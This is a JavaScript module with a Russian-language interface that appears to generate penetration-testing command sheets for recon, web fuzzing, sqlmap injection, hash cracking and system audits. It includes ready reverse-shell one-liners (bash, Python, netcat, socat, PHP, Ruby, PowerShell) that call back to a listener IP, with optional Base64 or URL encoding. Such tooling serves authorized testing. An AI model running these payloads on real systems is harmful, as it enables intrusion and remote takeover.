export const DEFAULTS={rhost:'example.test',lhost:'10.10.14.2',port:'4444',ports:'80,443,8080',url:'https://example.test/item?id=1',param:'id',body:'id=1',request:'request.txt',cookie:'',proxy:'',file:'test.txt',wordlist:'words.txt',hashfile:'hashes.txt',hashmode:'0',rate:'5',shell:'sh',platform:'all',encoding:'raw',domain:'DC=example,DC=test'};
export const FIELDS={
 rhost:{label:'Адрес цели / RHOST'},lhost:{label:'Твой IP / LHOST'},port:{label:'Порт / LPORT',type:'number'},ports:{label:'Порты',placeholder:'80,443 или 8000-8100'},url:{label:'URL',wide:true},param:{label:'Параметр'},body:{label:'Тело POST',wide:true},request:{label:'Файл запроса Burp'},cookie:{label:'Cookie',wide:true},proxy:{label:'HTTP-прокси',placeholder:'http://127.0.0.1:8080'},file:{label:'Имя или путь файла'},wordlist:{label:'Путь к словарю',wide:true},hashfile:{label:'Файл с хешами'},hashmode:{label:'Формат хеша',options:[['0','MD5 · 0'],['100','SHA-1 · 100'],['1400','SHA-256 · 1400'],['1000','NTLM · 1000'],['1800','sha512crypt · 1800'],['3200','bcrypt · 3200']]},rate:{label:'Запросов/с',type:'number'},shell:{label:'Оболочка',options:[['sh','/bin/sh'],['bash','/bin/bash']]},platform:{label:'Платформа',options:[['all','Все'],['linux','Linux / Unix'],['windows','Windows']]},encoding:{label:'Формат подключения',options:[['raw','Обычная команда'],['url','URL-кодирование'],['base64','Base64-текст']]},domain:{label:'База LDAP',wide:true}
};
export const CATEGORIES=[
 {id:'osint',name:'DNS и OSINT',icon:'radar',sub:'DNS-записи, публичные имена и сертификаты',fields:['rhost'],links:[['SecLists: DNS','https://github.com/danielmiessler/SecLists/tree/master/Discovery/DNS']]},
 {id:'recon',name:'Сеть и сервисы',icon:'network',sub:'Nmap, TCP, TLS, SMB и LDAP',fields:['rhost','ports'],extra:['port','domain']},
 {id:'web',name:'Веб-приложения',icon:'web',sub:'HTTP, пути, параметры и базовые проверки',fields:['url','wordlist','rate'],extra:['param','cookie','proxy'],links:[['Словари веб-путей','https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content'],['Пробы для XSS','https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/XSS']]},
 {id:'sql',name:'SQL-инъекции',icon:'database',sub:'sqlmap: URL, POST и файл запроса',fields:['url','param'],extra:['body','request','cookie','proxy'],links:[['SQL-пробы для Burp','https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/SQLi'],['Документация sqlmap','https://github.com/sqlmapproject/sqlmap/wiki/Usage']]},
 {id:'shell',name:'Reverse shell',icon:'terminal',sub:'Слушатель, подключение и интерактивный терминал',fields:['lhost','port','shell','platform'],extra:['encoding']},
 {id:'transfer',name:'Передача файлов',icon:'download',sub:'HTTP, curl, PowerShell и SCP',fields:['lhost','port','file']},
 {id:'passwords',name:'Хеши и пароли',icon:'key',sub:'Локальная проверка собственных хешей',fields:['hashfile','hashmode','wordlist'],links:[['Форматы Hashcat','https://hashcat.net/wiki/doku.php?id=example_hashes'],['Словари паролей','https://github.com/danielmiessler/SecLists/tree/master/Passwords']]},
 {id:'linux',name:'Аудит Linux',icon:'code',sub:'Права, процессы, сервисы и настройки',fields:[]},
 {id:'windows',name:'Аудит Windows',icon:'grid',sub:'Текущий контекст, службы, задачи и права',fields:['file']},
 {id:'files',name:'Файлы и код',icon:'box',sub:'Метаданные, хеши, зависимости и секреты',fields:['file']}
];
export function validHost(value){if(typeof value!=='string'||value.length>253||!value)return false;if(/^\d+(?:\.\d+){3}$/.test(value))return value.split('.').every(p=>Number(p)<=255&&String(Number(p))===p);if(/^[\d.]+$/.test(value))return false;return value.split('.').every(label=>/^[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?$/.test(label));}
export const validPort=value=>/^\d{1,5}$/.test(String(value))&&Number(value)>0&&Number(value)<=65535;
export function quote(value,terminal='posix'){return terminal==='powershell'?"'"+String(value).replaceAll("'","''")+"'":"'"+String(value).replaceAll("'","'\"'\"'")+"'";}
export function encode(text,format){if(format==='url')return encodeURIComponent(text);if(format==='base64')return btoa(Array.from(new TextEncoder().encode(text),c=>String.fromCharCode(c)).join(''));return text;}
export function generate(id,options={},terminal='posix'){
 const v={...DEFAULTS,...options},category=CATEGORIES.find(c=>c.id===id);if(!category)throw new Error('Неизвестный раздел');
 const used=[...category.fields,...(category.extra||[])];
 for(const name of ['rhost','lhost'])if(used.includes(name)&&!validHost(v[name]))throw new Error('Укажите корректный IPv4-адрес или домен без протокола и пути.');
 if(used.includes('port')&&!validPort(v.port))throw new Error('Порт: целое число от 1 до 65535.');
 if(used.includes('ports')&&(!/^\d{1,5}(?:-\d{1,5})?(?:,\d{1,5}(?:-\d{1,5})?)*$/.test(v.ports)||v.ports.split(/[-,]/).some(p=>!validPort(p))||v.ports.split(',').some(r=>r.includes('-')&&Number(r.split('-')[0])>Number(r.split('-')[1]))))throw new Error('Порты: 80,443 или диапазон 8000-8100. Допустимо 1–65535.');
 let url;
 if(used.includes('url')){try{url=new URL(v.url);}catch{throw new Error('Нужен полный URL: https://example.test/item?id=1');}if(!['http:','https:'].includes(url.protocol)||url.username||url.password)throw new Error('Используйте HTTP(S)-адрес без логина и пароля.');}
 if(used.includes('param')&&!/^[a-zA-Z0-9_.\[\]-]{1,80}$/.test(v.param))throw new Error('Имя параметра: буквы, цифры, точка, дефис или подчёркивание.');
 if(used.includes('rate')&&(!/^\d{1,3}$/.test(v.rate)||Number(v.rate)<1||Number(v.rate)>100))throw new Error('Скорость: от 1 до 100 запросов в секунду.');
 for(const name of ['file','hashfile','wordlist','request','cookie','proxy','body','domain'])if(used.includes(name)&&/[\r\n\0]/.test(String(v[name])))throw new Error('Поля должны занимать одну строку.');
 if(used.includes('hashmode')&&!FIELDS.hashmode.options.some(([value])=>value===String(v.hashmode)))throw new Error('Выберите формат хеша из списка.');
 if(!['sh','bash'].includes(v.shell))throw new Error('Выберите оболочку sh или bash.');
 const ps=terminal==='powershell',q=x=>quote(x,terminal),p=x=>quote(x,'powershell'),curl=ps?'curl.exe':'curl',Q=url?q(url.href):'',H=q(v.rhost),F=q(v.file),W=q(v.wordlist),P=Number(v.port),S=v.shell;
 const cookie=v.cookie?` -H ${q('Cookie: '+v.cookie)}`:'',proxy=v.proxy?` --proxy ${q(v.proxy)}`:'';
 const items=[];const add=(tool,title,command,note='',group='',platform='all')=>items.push({id:`${id}-${items.length}`,category:id,tool,title,command,note,group,platform});
 if(id==='osint'){
  for(const type of ['A','AAAA','MX','NS','TXT','CAA'])add('dig',`DNS · ${type}`,ps?`Resolve-DnsName -Name ${H} -Type ${type}`:`dig ${H} ${type} +noall +answer`,'Записи домена через системный DNS.','DNS');
  add('nslookup','Быстрое разрешение имени',`nslookup ${H}`,'Доступно в Linux и Windows.','DNS');
  add('whois','Регистрация домена',`whois ${H}`,'Нужна утилита whois.','Публичные данные');
  add('Subfinder','Пассивные поддомены',`subfinder -d ${H} -silent -o subdomains.txt`,'Сохранит имена в subdomains.txt.','Поддомены');
  add('Amass','Пассивная разведка',`amass enum -passive -d ${H}`,'Использует публичные источники.','Поддомены');
  add('dnsx','Проверить найденные имена','dnsx -l subdomains.txt -a -resp -o resolved.txt','На входе файл с доменами, по одному в строке.','Поддомены');
  add('curl','Сертификаты crt.sh',`${curl} --fail --max-time 30 ${q('https://crt.sh/?q=%25.'+v.rhost+'&output=json')}`,'JSON из журнала Certificate Transparency.','Публичные данные');
 }
 if(id==='recon'){
  add('Nmap','Выбранные TCP-порты',`nmap -sT -sV -p ${q(v.ports)} ${H}`,'TCP connect и определение версий.','Nmap');
  add('Nmap','100 частых портов',`nmap -sT --top-ports 100 ${H}`,'Быстрый начальный обзор.','Nmap');
  add('Nmap','Все TCP-порты',`nmap -sT -p- --max-rate 100 ${H}`,'Скорость ограничена до 100 пакетов/с.','Nmap');
  add('Nmap','Пропустить ping-проверку',`nmap -sT -Pn -p ${q(v.ports)} ${H}`,'Если узел не отвечает на этап обнаружения.','Nmap');
  add('Nmap','Сохранить отчёт',`nmap -sT -sV -p ${q(v.ports)} -oA rift-scan ${H}`,'Создаст .nmap, .xml и .gnmap.','Nmap');
  add('Nmap','UDP · выбранный порт',`sudo nmap -sU -p ${P} --max-rate 20 ${H}`,'Для Linux/WSL; нужны права на raw-сокеты.','Nmap','linux');
  add('Netcat','Проверить TCP-порт',`nc -vz -w 3 ${H} ${P}`,'Одиночная проверка соединения.','Сервисы');
  add('OpenSSL','Цепочка TLS-сертификатов',`openssl s_client -connect ${q(v.rhost+':'+P)} -servername ${H} -showcerts`,'Для TLS выберите соответствующий порт, обычно 443.','Сервисы');
  add('smbclient','Список SMB-ресурсов',`smbclient -L ${q('//'+v.rhost)} -N`,'Пробует доступ без пароля; права сервера определяют результат.','Сервисы','linux');
  add('ldapsearch','Базовая информация LDAP',`ldapsearch -x -H ${q('ldap://'+v.rhost)} -s base namingContexts`,'Чтение RootDSE, если сервер разрешает анонимный запрос.','Сервисы','linux');
  add('ldapsearch','Запрос в заданной базе',`ldapsearch -x -H ${q('ldap://'+v.rhost)} -b ${q(v.domain)} -s base`,'База LDAP задаётся в дополнительных параметрах.','Сервисы','linux');
 }
 if(id==='web'){
  add('curl','Скачать словарь веб-путей',`${curl} --fail --location -o ${W} ${q('https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt')}`,'Сохранит common.txt под именем из поля словаря.','Подготовка');
  add('curl','Полный HTTP-ответ',`${curl} -i --connect-timeout 5 --max-time 20${cookie}${proxy} ${Q}`,'Заголовки и тело без перехода по редиректам.','HTTP');
  add('curl','Только заголовки',`${curl} -I --max-time 20 ${Q}`,'Метод HEAD может отличаться от GET.','HTTP');
  add('curl','Цепочка редиректов',`${curl} -IL --max-redirs 5 --max-time 30 ${Q}`,'Покажет Location на каждом переходе.','HTTP');
  add('curl','Через Burp / ZAP',`${curl} -x ${q(v.proxy||'http://127.0.0.1:8080')} ${Q}`,'Прокси должен быть запущен; проверка TLS включена.','HTTP');
  add('HTTPie','Запрос HTTPie',`http --print=HhBb GET ${Q}`,'Выведет запрос и ответ.','HTTP');
  const paths=new URL(url);paths.search='';paths.hash='';paths.pathname=paths.pathname.replace(/\/$/,'')+'/FUZZ';
  add('ffuf','Пути и файлы',`ffuf -u ${q(paths.href)} -w ${W} -rate ${v.rate} -t 2 -mc all -fc 404 -of json -o rift-web.json`,'Для мягкого 404 подберите фильтр -fs или -fw.','Поиск содержимого');
  const params=new URL(url);params.searchParams.set('FUZZ','test');
  add('ffuf','Имена GET-параметров',`ffuf -u ${q(params.href)} -w ${W} -rate ${v.rate} -t 2 -mc all`,'Используйте словарь имён параметров.','Поиск содержимого');
  add('Feroxbuster','Рекурсивный поиск путей',`feroxbuster -u ${Q} -w ${W} --rate-limit ${v.rate} -t 2 -d 2`,'Глубина ограничена двумя уровнями.','Поиск содержимого');
  add('Gobuster','Поиск директорий',`gobuster dir -u ${Q} -w ${W} -t 2`,'Сравнивайте ответы с несуществующим путём.','Поиск содержимого');
  add('WhatWeb','Определить технологии',`whatweb ${Q}`,'Признаки технологий по HTTP-ответу.','Проверки');
  add('httpx','HTTP-метаданные',ps?`${p(url.href)} | httpx -status-code -title -tech-detect`:`printf '%s\\n' ${Q} | httpx -status-code -title -tech-detect`,'httpx от ProjectDiscovery, не Python-библиотека.','Проверки');
  add('Nuclei','Шаблоны определения технологий',`nuclei -u ${Q} -tags tech -rl ${v.rate} -c 2 -o rift-nuclei.txt`,'Использует установленные шаблоны с тегом tech.','Проверки');
  add('Dalfox','XSS · выбранный параметр',`dalfox scan ${Q} --param ${q(v.param)} --rate-limit ${v.rate} --workers 2 --format json --output rift-xss.json${v.cookie?` --cookies ${q(v.cookie)}`:''}`,'Синтаксис Dalfox v3. Результат перепроверьте в браузере.','Проверки');
  add('curl','Проверить CORS',`${curl} -i -H ${q('Origin: https://other.example')}${cookie} ${Q}`,'Смотрите Access-Control-Allow-Origin и Allow-Credentials.','Проверки');
 }
 if(id==='sql'){
  const tool=ps?'py sqlmap/sqlmap.py':'sqlmap';
  const opts=` -p ${q(v.param)} --batch --level=1 --risk=1 --threads=1 --timeout=10 --retries=1${v.cookie?` --cookie=${q(v.cookie)}`:''}${v.proxy?` --proxy=${q(v.proxy)}`:''}`;
  add('sqlmap','Проверить GET-параметр',`${tool} -u ${Q}${opts} --technique=BEU`,'Техники B: логические сравнения, E: ошибки, U: UNION.');
  add('sqlmap','Проверить POST-параметр',`${tool} -u ${Q} --data=${q(v.body)}${opts} --technique=BEU`,'Тело запроса задаётся в дополнительных параметрах.');
  add('sqlmap','Запрос из Burp',`${tool} -r ${q(v.request)}${opts}`,'Сохраните обычный HTTP-запрос в файл, не XML-экспорт.');
  add('sqlmap','Проверка по времени',`${tool} -u ${Q}${opts} --technique=T --time-sec=3`,'Увеличивает время ответа; нестабильная сеть даёт ложные результаты.');
  add('sqlmap','Сохранить подробный вывод',`${tool} -u ${Q}${opts} --technique=BEU -v 3 --output-dir=${q('rift-sqlmap')}`,'Журналы появятся в указанной директории.');
  add('sqlmap','Список баз после подтверждения',`${tool} -u ${Q}${opts} --dbs`,'Для подтверждённой инъекции в согласованной тестовой среде.');
 }
 if(id==='shell'){
  add('Netcat','Netcat · listener',`nc -lvn ${P}`,'Сначала запустите слушатель на своей машине.','Слушатель','linux');
  add('Ncat','Ncat · listener',`ncat -lvnp ${P}`,'Входит в комплект Nmap.','Слушатель');
  add('rlwrap','Listener с историей',`rlwrap ncat -lvnp ${P}`,'rlwrap добавляет редактирование строки.','Слушатель','linux');
  add('Bash','Bash · TCP',`bash -c 'bash -i >& /dev/tcp/${v.lhost}/${P} 0>&1'`,'Нужен Bash с поддержкой /dev/tcp.','Подключение','linux');
  add('Python','Python 3',`python3 -c 'import os,socket,subprocess;s=socket.socket();s.connect(("${v.lhost}",${P}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/${S}","-i"])'`,'Нужны Python 3 и Unix-оболочка.','Подключение','linux');
  add('Ncat','Ncat · обратная оболочка',`ncat ${v.lhost} ${P} -e /bin/${S}`,'Вариант Ncat поддерживает -e.','Подключение','linux');
  add('Netcat','Netcat · реализация с -e',`nc ${v.lhost} ${P} -e /bin/${S}`,'В OpenBSD nc ключа -e нет.','Подключение','linux');
  add('Socat','Socat · обратная оболочка',`socat TCP:${v.lhost}:${P} EXEC:/bin/${S}`,'Socat должен быть установлен на стороне подключения.','Подключение','linux');
  add('PHP','PHP · CLI',`php -r '$s=fsockopen("${v.lhost}",${P});proc_open("/bin/${S} -i",array(0=>$s,1=>$s,2=>$s),$pipes);'`,'Нужны разрешённые fsockopen и proc_open.','Подключение','linux');
  add('Ruby','Ruby',`ruby -rsocket -e 's=TCPSocket.new("${v.lhost}",${P});exec("/bin/${S}","-i",:in=>s,:out=>s,:err=>s)'`,'Нужны Ruby и Unix-оболочка.','Подключение','linux');
  add('PowerShell','PowerShell · Windows',`$c=New-Object Net.Sockets.TCPClient("${v.lhost}",${P});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=[Text.Encoding]::UTF8.GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$o=[Text.Encoding]::UTF8.GetBytes($r+'PS '+(Get-Location).Path+'> ');$s.Write($o,0,$o.Length);$s.Flush()};$c.Close()`,'Обычное TCP-соединение без шифрования.','Подключение','windows');
  add('Python','Создать PTY',`python3 -c 'import pty;pty.spawn("/bin/${S}")'`,'Выполняется уже внутри полученной Unix-оболочки.','Терминал','linux');
  add('stty','Настроить локальный терминал','stty raw -echo; fg','Сначала Ctrl+Z в оболочке; затем команда в локальном терминале.','Терминал','linux');
  add('Bash','Настроить TERM','export TERM=xterm','Выполнить после возврата в удалённую оболочку.','Терминал','linux');
 }
 if(id==='transfer'){
  const remote='http://'+v.lhost+':'+P+'/'+encodeURIComponent(v.file.split(/[\\/]/).pop());
  add('Python','HTTP-сервер из папки share',`python3 -m http.server ${P} --bind ${q(v.lhost)} --directory ./share`,'Раздаётся только содержимое ./share.','Раздача','linux');
  add('Python','HTTP-сервер · Windows',`py -m http.server ${P} --bind ${p(v.lhost)} --directory .\share`,'Выполняется в PowerShell.','Раздача','windows');
  add('curl','Скачать через curl',`${curl} --fail --show-error -o ${F} ${q(remote)}`,'Сохранит файл по указанному пути, заменяя одноимённый.','Получение');
  add('wget','Скачать через wget',`wget -O ${F} ${q(remote)}`,'Для Linux/WSL.','Получение','linux');
  add('PowerShell','Скачать через PowerShell',`Invoke-WebRequest -Uri ${p(remote)} -OutFile ${p(v.file)}`,'Встроенный HTTP-клиент Windows.','Получение','windows');
  add('SCP','Передать по SSH',`scp -P ${P} ${F} ${q('user@'+v.lhost+':./'+v.file.split(/[\\/]/).pop())}`,'Замените user на свой SSH-логин и выберите SSH-порт.','Передача');
  add('sha256sum','SHA-256 · Linux',`sha256sum ${F}`,'Сравните хеш с эталоном после передачи.','Целостность','linux');
  add('PowerShell','SHA-256 · Windows',`Get-FileHash -Algorithm SHA256 -LiteralPath ${p(v.file)}`,'Проверка полученного файла.','Целостность','windows');
 }
 if(id==='passwords'){
  add('Hashcat','Словарная проверка',`hashcat -m ${v.hashmode} -a 0 ${q(v.hashfile)} ${W}`,'Для собственных тестовых хешей. Формат задаётся отдельно.');
  add('Hashcat','Показать найденные значения',`hashcat -m ${v.hashmode} ${q(v.hashfile)} --show`,'Использует локальный potfile Hashcat.');
  add('Hashcat','Устройства вычисления','hashcat -I','Покажет доступные устройства и драйверы.');
  add('Hashcat','Производительность выбранного формата',`hashcat -m ${v.hashmode} -b`,'Локальный benchmark, файл хешей не используется.');
  add('John the Ripper','Проверка по словарю',`john --wordlist=${W} ${q(v.hashfile)}`,'Автоопределение формата может требовать уточнения через --format.');
  add('John the Ripper','Результат John',`john --show ${q(v.hashfile)}`,'Покажет локально восстановленные значения.');
 }
 if(id==='linux'){
  for(const [tool,title,command,note]of [
   ['id','Пользователь и группы','id','Текущий контекст процесса.'],['uname','Ядро и архитектура','uname -a','Версия ядра сама по себе не подтверждает уязвимость.'],['cat','Дистрибутив','cat /etc/os-release','Название и версия ОС.'],['sudo','Делегированные команды','sudo -n -l','Без интерактивного запроса пароля.'],['ss','Слушающие сокеты','ss -lntup','Часть сведений о процессах требует дополнительных прав.'],['ps','Процессы','ps aux','Запущенные процессы и их владельцы.'],['getcap','Capabilities','getcap -r /usr/bin /usr/sbin 2>/dev/null','Проверка привилегий исполняемых файлов.'],['find','SUID в системных каталогах','find /usr/bin /usr/sbin -type f -perm -4000 2>/dev/null','Инвентаризация, без изменения файлов.'],['find','Доступные для записи каталоги','find /opt /usr/local -type d -writable 2>/dev/null','Проверьте, кому принадлежат найденные пути.'],['systemctl','Таймеры systemd','systemctl list-timers --all','Планировщик заданий.'],['crontab','Свой crontab','crontab -l','Расписание текущего пользователя.'],['ls','Системные задания cron','ls -la /etc/cron.d /etc/cron.daily','Права и владельцы заданий.']])add(tool,title,command,note,'','linux');
 }
 if(id==='windows'){
  for(const [tool,title,command,note]of [
   ['whoami','Пользователь, группы и привилегии','whoami /all','Текущий токен безопасности.'],['systeminfo','Сведения о системе','systeminfo','Версия Windows, архитектура и обновления.'],['PowerShell','Службы и пути','Get-CimInstance Win32_Service | Select-Object Name,StartName,PathName,State','Анализ конфигурации без её изменения.'],['PowerShell','Сетевые соединения','Get-NetTCPConnection | Sort-Object LocalPort','Локальные TCP-сокеты.'],['PowerShell','Процессы','Get-Process | Select-Object Name,Id,Path','Пути могут быть недоступны для части процессов.'],['schtasks','Запланированные задачи','schtasks /query /fo LIST /v','Подробный список заданий.'],['icacls','Права на файл',`icacls ${p(v.file)}`,'Укажите существующий путь Windows.'],['PowerShell','Члены локальных администраторов',`Get-LocalGroup -SID 'S-1-5-32-544' | Get-LocalGroupMember`,'Использует SID, не зависит от языка названия группы.'],['PowerShell','Установленные обновления','Get-HotFix','Часть обновлений может не отображаться этим способом.']])add(tool,title,command,note,'','windows');
 }
 if(id==='files'){
  add('file','Определить тип',`file ${F}`,'По содержимому, а не только по расширению.','','linux');
  add('ExifTool','Метаданные',`exiftool ${F}`,'Чтение метаданных без их изменения.');
  add('strings','Печатные строки',`strings -n 8 ${F}`,'Строки длиной от 8 символов.','','linux');
  add('sha256sum','Контрольная сумма',`sha256sum ${F}`,'SHA-256 файла.','','linux');
  add('PowerShell','Контрольная сумма Windows',`Get-FileHash -Algorithm SHA256 -LiteralPath ${p(v.file)}`,'Встроенный PowerShell.','','windows');
  add('Gitleaks','Секреты в текущем Git-репозитории','gitleaks git . --redact','Вывод секретов скрывается.');
  add('Trivy','Текущая директория','trivy fs .','Зависимости и конфигурация проекта.');
  add('Trivy','Образ контейнера',`trivy image ${q('image:tag')}`,'Замените image:tag на имя своего образа.');
  add('Semgrep','Статический анализ','semgrep scan --config auto .','Подбирает правила под текущий проект.');
 }
 return items.filter(c=>id!=='shell'||v.platform==='all'||c.platform==='all'||c.platform===v.platform).map(c=>({...c,raw:c.command,command:id==='shell'&&c.group==='Подключение'?encode(c.command,v.encoding):c.command,encoded:id==='shell'&&c.group==='Подключение'&&v.encoding!=='raw'}));
}
